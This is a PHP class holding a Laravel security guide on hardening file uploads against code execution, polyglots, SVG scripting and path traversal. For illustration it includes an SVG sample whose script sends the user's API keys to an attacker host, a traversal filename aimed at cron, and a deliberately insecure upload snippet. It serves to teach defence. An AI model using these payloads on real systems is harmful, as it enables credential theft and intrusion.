<?php

namespace App\Services\Articles;

class Article06SecureFileUploads implements ArticleDefinitionInterface
{
    public function get(): array
    {
        return [
            'title' => 'Secure File Uploads in Laravel: Validation and Security',
            'slug' => 'secure-file-uploads-laravel-validation-security',
            'excerpt' => 'A definitive security handbook for implementing bulletproof file uploads in Laravel, preventing Remote Code Execution (RCE), polyglot exploits, SVG XSS, and path traversal.',
            'seo_title' => 'Secure File Uploads in Laravel: Validation & Security Guide',
            'meta_description' => 'Prevent Remote Code Execution and upload vulnerabilities in Laravel. Learn MIME verification, magic bytes inspection, SVG sanitization, and isolated storage.',
            'keywords' => 'secure file upload laravel, rce prevention upload, mime validation, laravel file types, magic bytes finfo, svg xss prevention, private s3 storage, image re-encoding',
            'category_slug' => 'tech',
            'canonical_url' => 'https://cypherlab.in/blog/secure-file-uploads-laravel-validation-security',
            'html' => <<<'HTML'
<div class="article-content">
    <p class="lead">Allowing users to upload files to a web server is one of the most perilous functionalities in application development. If an attacker succeeds in uploading an executable script (such as a <code>.php</code>, <code>.phar</code>, or polyglot file) and tricking the web server into executing it, they achieve unrestricted <strong>Remote Code Execution (RCE)</strong>. This guide explains how file upload exploits work under the hood and implements a defense-in-depth security architecture in Laravel.</p>

    <h2 id="the-threat-landscape-common-upload-attack-vectors">The Threat Landscape: Common Upload Attack Vectors</h2>
    <p>A secure upload architecture must defend against multiple distinct threat vectors:</p>

    <ul>
        <li><strong>Direct Remote Code Execution (RCE):</strong> Uploading files with executable extensions (<code>avatar.php</code>, <code>shell.phtml</code>, <code>script.php5</code>) directly into public document roots where Nginx or Apache executes them.</li>
        <li><strong>MIME-Type & Extension Spoofing:</strong> An attacker renames a PHP webshell to <code>invoice.jpg</code> while leaving raw PHP tags inside the file body. If the server only checks the client-supplied header or extension, the payload is accepted.</li>
        <li><strong>SVG Stored Cross-Site Scripting (XSS):</strong> Scalable Vector Graphics (SVG) are XML documents. They can contain inline <code>&lt;script&gt;</code> tags. When viewed directly in a browser, the JavaScript executes within the application's origin, stealing session cookies and auth tokens.</li>
        <li><strong>Path Traversal Attacks:</strong> Utilizing filenames containing dot-dot-slash (e.g., <code>../../../../etc/cron.d/malicious</code>) to write files into sensitive operating system directories.</li>
        <li><strong>Zip Bombs & Decompression Denial of Service:</strong> Tiny compressed archives that expand into hundreds of gigabytes, consuming all server disk space and crashing database services.</li>
    </ul>

    <h2 id="the-golden-rule-never-trust-client-metadata">The Golden Rule: Never Trust Client Metadata</h2>
    <p>A fatal vulnerability in insecure applications is relying on client-provided metadata:</p>

<pre><code class="language-php">// HIGH VULNERABILITY: Do NOT do this!
$file = $request->file('avatar');

// Client controls both of these values completely via HTTP headers!
$clientExt = $file->getClientOriginalExtension(); // e.g. "php"
$clientMime = $file->getClientMimeType();         // easily faked as "image/jpeg"

// Attacker easily uploads a webshell:
$file->move(public_path('uploads'), $file->getClientOriginalName());</code></pre>

    <p>In HTTP multipart requests, the client specifies both the filename and the <code>Content-Type</code> header. An attacker using cURL or Burp Suite can trivially submit a PHP script while declaring <code>Content-Type: image/png</code>.</p>

    <h2 id="comprehensive-validation-in-laravel">Comprehensive Validation with Laravel Rules</h2>
    <p>Modern Laravel provides the fluent <code>Illuminate\Validation\Rules\File</code> class to enforce rigorous file constraints:</p>

<pre><code class="language-php">namespace App\Http\Requests;

use Illuminate\Foundation\Http\FormRequest;
use Illuminate\Validation\Rules\File;

class StoreAvatarRequest extends FormRequest
{
    public function authorize(): bool
    {
        return true;
    }

    public function rules(): array
    {
        return [
            'avatar' => [
                'required',
                File::image()
                    ->min('10kb')
                    ->max('5mb')
                    ->dimensions(File::image()->dimensions()->maxWidth(2000)->maxHeight(2000)),
            ],
            'document' => [
                'nullable',
                File::types(['pdf', 'docx', 'xlsx'])
                    ->max('10mb'),
            ],
        ];
    }
}</code></pre>

    <p>Under the hood, Laravel's <code>File::image()</code> rule does not check the file extension. Instead, it reads the <strong>magic bytes</strong> (file signature header) using PHP's native <code>finfo</code> extension to determine the authentic MIME type.</p>

    <h2 id="server-side-content-inspection-magic-bytes">Server-Side Content Inspection: Magic Bytes & Finfo</h2>
    <p>Every genuine file format begins with a standardized byte sequence known as a file signature or "magic number". For example:</p>
    <ul>
        <li><strong>PNG:</strong> <code>89 50 4E 47 0D 0A 1A 0A</code> (Hex)</li>
        <li><strong>JPEG:</strong> <code>FF D8 FF</code></li>
        <li><strong>PDF:</strong> <code>25 50 44 46</code> (<code>%PDF</code>)</li>
    </ul>

    <p>You can verify magic bytes programmatically using PHP's <code>finfo</code> wrapper:</p>

<pre><code class="language-php">use Illuminate\Http\UploadedFile;

function verifyTrueMimeType(UploadedFile $file, array $allowedMimes): bool
{
    $finfo = new \finfo(FILEINFO_MIME_TYPE);
    $realMime = $finfo->file($file->getRealPath());

    return in_array($realMime, $allowedMimes, true);
}</code></pre>

    <h2 id="neutralizing-polyglots-re-encoding-images">Neutralizing Polyglots: Image Re-Encoding</h2>
    <p>A sophisticated attack vector is the <strong>polyglot file</strong>: a valid image file that also contains executable PHP code embedded inside EXIF metadata or comment blocks. If the server passes the file through to PHP or an unhardened web server, the payload triggers.</p>

    <p>The definitive mitigation for image uploads is <strong>re-encoding</strong>. By passing the uploaded file through an image processing library, the image data is completely repainted pixel-by-pixel into a fresh file. All EXIF metadata, embedded strings, and polyglot payloads are stripped permanently.</p>

    <h3 id="option-a-intervention-image-v3">Option A: Using Intervention Image v3</h3>
    <p><em>(Note: Intervention Image is an optional third-party library, not included with Laravel by default. Install it via Composer: <code>composer require intervention/image-laravel</code>)</em>:</p>

<pre><code class="language-php">use Intervention\Image\Laravel\Facades\Image;
use Illuminate\Support\Str;
use Illuminate\Support\Facades\Storage;

public function storeSanitizedAvatarWithIntervention(UploadedFile $uploadedFile): string
{
    // Generate an unguessable UUID filename
    $safeFilename = Str::uuid() . '.webp';
    $storagePath = 'avatars/' . $safeFilename;

    // Read, sanitize, resize, and convert to WebP
    $image = Image::read($uploadedFile->getRealPath());
    
    // Scale proportionally within safe bounds
    $image->scaleDown(width: 800, height: 800);

    // Encode to modern WebP format with clean compression
    $encoded = $image->toWebp(quality: 85);

    // Save to isolated, non-public storage
    Storage::disk('private')->put($storagePath, (string) $encoded);

    return $safeFilename;
}</code></pre>

    <h3 id="option-b-native-php-gd-zero-dependency">Option B: Native PHP GD (Zero External Dependencies)</h3>
    <p>If you prefer not to install external Composer packages, PHP's built-in <strong>GD extension</strong> can re-encode images directly:</p>

<pre><code class="language-php">use Illuminate\Support\Str;
use Illuminate\Support\Facades\Storage;
use Symfony\Component\HttpKernel\Exception\BadRequestHttpException;

public function storeSanitizedAvatarNativeGd(UploadedFile $uploadedFile): string
{
    $realPath = $uploadedFile->getRealPath();
    $rawBinary = file_get_contents($realPath);

    // Repaint image buffer from raw binary (neutralizes metadata and embedded payloads)
    $imageResource = @imagecreatefromstring($rawBinary);

    if ($imageResource === false) {
        throw new BadRequestHttpException('Corrupted or invalid image data.');
    }

    $safeFilename = Str::uuid() . '.webp';
    $storagePath = 'avatars/' . $safeFilename;

    // Output clean WebP into memory buffer
    ob_start();
    imagewebp($imageResource, null, 85);
    $cleanWebpData = ob_get_clean();
    imagedestroy($imageResource);

    // Save clean bytes to private storage
    Storage::disk('private')->put($storagePath, $cleanWebpData);

    return $safeFilename;
}</code></pre>

    <h2 id="antivirus-integration-clamav-scanning">Antivirus Integration: Scanning Uploads with ClamAV</h2>
    <p>For applications handling public document uploads (such as job applicant resumes or invoices), MIME validation alone is insufficient to detect malicious macro-enabled PDFs or embedded trojans. Integrating an on-premise antivirus engine like <strong>ClamAV</strong> provides automated quarantine:</p>

<pre><code class="language-php">namespace App\Services\Security;

use Illuminate\Http\UploadedFile;
use Symfony\Component\Process\Process;

class MalwareScanner
{
    /**
     * Scan file with local ClamAV daemon.
     */
    public function scan(UploadedFile $file): bool
    {
        // Execute clamdscan (daemon mode for high performance)
        $process = new Process(['clamdscan', '--no-summary', $file->getRealPath()]);
        $process->run();

        // Exit code 0 means clean, 1 means infected, 2 means error
        if ($process->getExitCode() === 1) {
            \Log::channel('security')->alert('Malware detected in upload: ' . $file->getClientOriginalName(), [
                'output' => $process->getOutput(),
                'ip' => request()->ip(),
            ]);

            return false;
        }

        return $process->isSuccessful();
    }
}</code></pre>

    <h2 id="content-security-policy-for-user-uploads">Content-Security-Policy (CSP) for Uploaded Assets</h2>
    <p>When delivering user-uploaded files, enforce strict HTTP headers to prevent browsers from interpreting uploaded content as executable HTML or scripts:</p>

<pre><code class="language-php">namespace App\Http\Middleware;

use Closure;
use Illuminate\Http\Request;
use Symfony\Component\HttpFoundation\Response;

class SecureAssetHeadersMiddleware
{
    public function handle(Request $request, Closure $next): Response
    {
        $response = $next($request);

        if ($request->is('downloads/*') || $request->is('uploads/*')) {
            // Prevent MIME sniffing
            $response->headers->set('X-Content-Type-Options', 'nosniff');
            
            // Disallow framing to block clickjacking
            $response->headers->set('X-Frame-Options', 'DENY');

            // Strictly restrict browser script execution on downloaded payloads
            $response->headers->set('Content-Security-Policy', "default-src 'none'; style-src 'unsafe-inline'; sandbox");
        }

        return $response;
    }
}</code></pre>

    <h2 id="the-svg-xss-danger-sanitization-or-exclusion">The SVG XSS Danger: Sanitization or Exclusion</h2>
    <p>SVGs are XML files. If you allow users to upload avatars as SVGs, an attacker can upload an SVG containing:</p>

<pre><code class="language-xml">&lt;svg xmlns="http://www.w3.org/2000/svg"&gt;
    &lt;script&gt;
        fetch('/api/user/keys')
            .then(res => res.json())
            .then(data => new Image().src='https://attacker.com/steal?c=' + JSON.stringify(data));
    &lt;/script&gt;
&lt;/svg&gt;</code></pre>

    <p><strong>Security Guidelines for SVGs:</strong></p>
    <ul>
        <li><strong>Prefer Raster Formats:</strong> Disallow SVG uploads for general public users. Restrict avatars to JPEG, PNG, and WebP.</li>
        <li><strong>Sanitize XML:</strong> If SVGs are mandatory (e.g., logo uploads), run them through an XML sanitizer (like <code>enshrined/svg-sanitize</code>) to strip all script tags, external entities, and event handlers.</li>
        <li><strong>Serve as Attachments:</strong> When serving user SVGs, force download headers or serve them from a sandboxed domain with <code>Content-Disposition: attachment</code> and <code>Content-Security-Policy: default-src 'none'</code>.</li>
    </ul>

    <h2 id="safe-storage-architecture">Safe Storage Architecture: Outside the Web Root</h2>
    <p>Files should never be stored in <code>public/</code> where the web server can directly execute scripts. Instead, implement a two-tier storage pattern:</p>

    <ol>
        <li><strong>Store in Non-Public Storage:</strong> Save uploads to <code>storage/app/private</code> or a private cloud bucket (e.g., AWS S3 with public access disabled).</li>
        <li><strong>Serve via Streaming Controllers:</strong> Verify user authentication before streaming the file with proper security headers:</li>
    </ol>

<pre><code class="language-php">use Illuminate\Support\Facades\Storage;
use Symfony\Component\HttpFoundation\StreamedResponse;

public function downloadInvoice(string $filename): StreamedResponse
{
    $path = 'invoices/' . $filename;

    if (! Storage::disk('private')->exists($path)) {
        abort(404, 'File not found.');
    }

    // Authorize that the current user owns this invoice
    $this->authorize('viewInvoice', $filename);

    return Storage::disk('private')->response($path, $filename, [
        'Content-Type' => 'application/pdf',
        'X-Content-Type-Options' => 'nosniff',
        'Content-Security-Policy' => "default-src 'none'",
    ]);
}</code></pre>

    <h2 id="web-server-hardening-nginx-and-apache">Web Server Hardening: Nginx & Apache</h2>
    <p>Even if an attacker somehow writes a malicious file into your uploads directory, configure your web server to strictly refuse execution:</p>

    <h3 id="nginx-hardening">Nginx Upload Directory Configuration</h3>
<pre><code class="language-nginx"># Deny PHP execution in uploads directory
location ^~ /uploads/ {
    # Ensure PHP handler is never invoked
    location ~ \.php$ {
        deny all;
    }
    
    # Restrict script execution entirely
    add_header X-Content-Type-Options nosniff;
}</code></pre>

    <h3 id="apache-htaccess-hardening">Apache .htaccess Configuration</h3>
<pre><code class="language-apache"># Place inside public/uploads/.htaccess
&lt;FilesMatch "\.(php|php5|phtml|phar|sh|cgi|pl)$"&gt;
    Order Deny,Allow
    Deny from all
&lt;/FilesMatch&gt;
php_flag engine off</code></pre>

    <h2 id="production-readiness-checklist">Production Readiness Checklist</h2>
    <div class="checklist">
        <ul>
            <li>[ ] Replaced <code>getClientOriginalExtension()</code> with Laravel's <code>File::types()</code> or <code>File::image()</code> rules.</li>
            <li>[ ] Stored all uploaded files with randomly generated UUID filenames rather than original client names.</li>
            <li>[ ] Re-encoded user-uploaded images (JPEG/PNG/WebP) to neutralize polyglot payloads.</li>
            <li>[ ] Stored uploaded files outside the public document root or in private cloud storage.</li>
            <li>[ ] Added <code>X-Content-Type-Options: nosniff</code> headers to prevent browser MIME sniffing.</li>
            <li>[ ] Disabled PHP and CGI execution inside all public uploads directories on Nginx/Apache.</li>
        </ul>
    </div>

    <h2 id="frequently-asked-questions">Frequently Asked Questions</h2>
    <div class="faq-item">
        <h3>Is checking file extensions with in_array() safe?</h3>
        <p>No. File extensions are easily manipulated. An attacker can name a file <code>payload.php.jpg</code> (double extension) or <code>payload.php%00.jpg</code> (null-byte injection). Always validate genuine MIME types via magic bytes and store files under server-generated names.</p>
    </div>
    <div class="faq-item">
        <h3>How can I safely accept PDF uploads?</h3>
        <p>Validate the MIME type as <code>application/pdf</code>, inspect the first 4 bytes for <code>%PDF</code>, generate a random filename, store on private disk storage, and serve with <code>Content-Disposition: attachment</code> to prevent in-browser PDF JavaScript exploits.</p>
    </div>

    <h2 id="technical-references">Technical References</h2>
    <ul>
        <li><a href="https://laravel.com/docs/validation#rule-file" target="_blank" rel="noopener">Laravel Official Documentation: File Validation Rules</a></li>
        <li><a href="https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload" target="_blank" rel="noopener">OWASP Foundation: Unrestricted File Upload Guidance</a></li>
        <li><a href="/tools/image-compressor">CypherLab Visual Forge: Secure In-Browser Image Compression</a></li>
        <li><a href="/blog">CypherLab Security Series: Hardening Production PHP</a></li>
    </ul>
</div>
HTML
        ];
    }
}
